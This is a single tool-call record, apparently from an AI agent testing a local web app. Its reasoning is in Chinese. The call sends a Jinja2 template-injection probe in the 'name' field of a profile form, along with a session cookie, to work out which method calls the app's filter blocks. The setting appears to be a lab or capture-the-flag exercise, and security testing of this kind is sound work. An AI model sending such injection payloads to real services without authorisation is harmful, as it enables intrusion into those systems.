# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证request.environ.get()方法调用是否触发500以区分方法拦截与键值不存在

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示environ.get方法可安全调用，500表示方法调用本身被拦截","directly_call_identifier":"test_environ_get_method_safe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if request.environ.get('PATH_INFO') %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证request.environ.get()方法调用是否触发500以区分方法拦截与键值不存在","next_movements":[{"id":"test_request_environ_read","op":"doing"}]}
```

